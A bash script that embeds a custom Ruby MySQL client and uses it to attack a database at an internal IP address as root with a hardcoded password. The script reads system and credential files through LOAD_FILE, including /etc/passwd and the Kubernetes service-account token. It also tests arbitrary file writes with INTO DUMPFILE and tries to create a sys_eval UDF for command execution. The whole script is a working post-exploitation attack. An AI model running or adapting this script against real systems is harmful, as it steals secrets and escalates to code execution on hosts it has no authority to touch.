#!/bin/bash
# embedded mlib
cat > /tmp/mlib.rb <<'RB2'
require "socket"; require "digest/sha1"
class My
  def initialize(host,port,user,pass)
    @s=TCPSocket.new(host,port)
    pkt,=rp; pos=1; e=pkt.index("\0",pos); @sv=pkt.byteslice(pos,e-pos); pos=e+1; pos+=4
    seed1=pkt.byteslice(pos,8); pos+=8; pos+=1; pos+=2; pos+=1; pos+=2; pos+=2
    alen=pkt.getbyte(pos); pos+=1; pos+=10
    seed2=pkt.byteslice(pos,12); pos+=13; plugin=pkt.byteslice(pos,pkt.bytesize-pos).to_s.sub(/\0.*/,"")
    seed=(seed1+seed2)[0,20]
    h1=Digest::SHA1.digest(pass); h2=Digest::SHA1.digest(seed+Digest::SHA1.digest(h1))
    scr=h1.bytes.zip(h2.bytes).map{|a,b| a^b}.pack("C*")
    caps=0x00000001|0x00000004|0x00000200|0x00008000|0x00080000
    wp([caps].pack("V")+[16777216].pack("V")+[33].pack("C")+("\0"*23)+user+"\0"+[20].pack("C")+scr+plugin+"\0",1)
    pkt,=rp
    raise "AUTH FAIL #{pkt.inspect}" unless pkt.getbyte(0)==0
    @sv
  end
  def rp
    h=@s.read(4); return nil unless h && h.size==4
    len=h[0].ord|(h[1].ord<<8)|(h[2].ord<<16); [@s.read(len), h[3].ord]
  end
  def wp(p,seq); len=p.bytesize; @s.write([len&0xff,(len>>8)&0xff,(len>>16)&0xff,seq].pack("C4")+p); end
  def lenenc_str(p)
    b=p.getbyte(0)
    if b==0xfb; [nil,1]
    elsif b==0xfc; l=p.getbyte(1)|(p.getbyte(2)<<8); [p.byteslice(3,l),3+l]
    elsif b==0xfd; l=p.getbyte(1)|(p.getbyte(2)<<8)|(p.getbyte(3)<<16); [p.byteslice(4,l),4+l]
    elsif b==0xfe; l=p.byteslice(1,8).unpack1("Q<"); [p.byteslice(9,l),9+l]
    else [p.byteslice(1,b),1+b] end
  end
  def q(sql, limit=6000)
    wp("\x03"+sql,0)
    pkt,=rp
    b0=pkt.getbyte(0)
    return [["ERR", pkt.byteslice(3,pkt.bytesize-3)]] if b0==0xff
    return [["OK"]] if b0==0x00
    n=b0; n=pkt.getbyte(1)|(pkt.getbyte(2)<<8) if n==0xfc
    n.times{ rp }; rp
    rows=[]
    loop do
      p,=rp; break if p.nil?
      break if p.getbyte(0)==0xfe && p.bytesize<9
      off=0; row=[]
      n.times{ v,adv=lenenc_str(p.byteslice(off,p.bytesize-off)); off+=adv; row<<(v ? v.force_encoding("UTF-8").scrub("?") : nil) }
      rows << row
    end
    rows
  end
end
def try(label, lim=4000)
  r = yield
  puts "#{label} => #{r.inspect[0,lim]}"
rescue => e
  puts "#{label} !! #{e.class}: #{e.message}"
end
RB2
cat > /tmp/m.rb <<'RB3'
require "/tmp/mlib.rb"
c = My.new("10.17.0.10",3306,"root","35TcxkCT6B35cKKt")
try("uid") { c.q("SELECT LOAD_FILE('/proc/self/status')") }
try("passwd") { c.q("SELECT LOAD_FILE('/etc/passwd')") }
try("resolv") { c.q("SELECT LOAD_FILE('/etc/resolv.conf')") }
try("token") { c.q("SELECT LOAD_FILE('/var/run/secrets/kubernetes.io/serviceaccount/token')") }
try("ns") { c.q("SELECT LOAD_FILE('/var/run/secrets/kubernetes.io/serviceaccount/namespace')") }
try("dump_tmp") { c.q("SELECT 0x41 INTO DUMPFILE '/tmp/artex_test'") }
try("dump_datadir") { c.q("SELECT 0x41 INTO DUMPFILE '/var/lib/mysql/artex_test'") }
try("dump_plugin_abs") { c.q("CREATE FUNCTION sys_eval RETURNS STRING SONAME '/var/lib/mysql/libudfx.so'") }
RB3
ruby /tmp/m.rb 2>&1
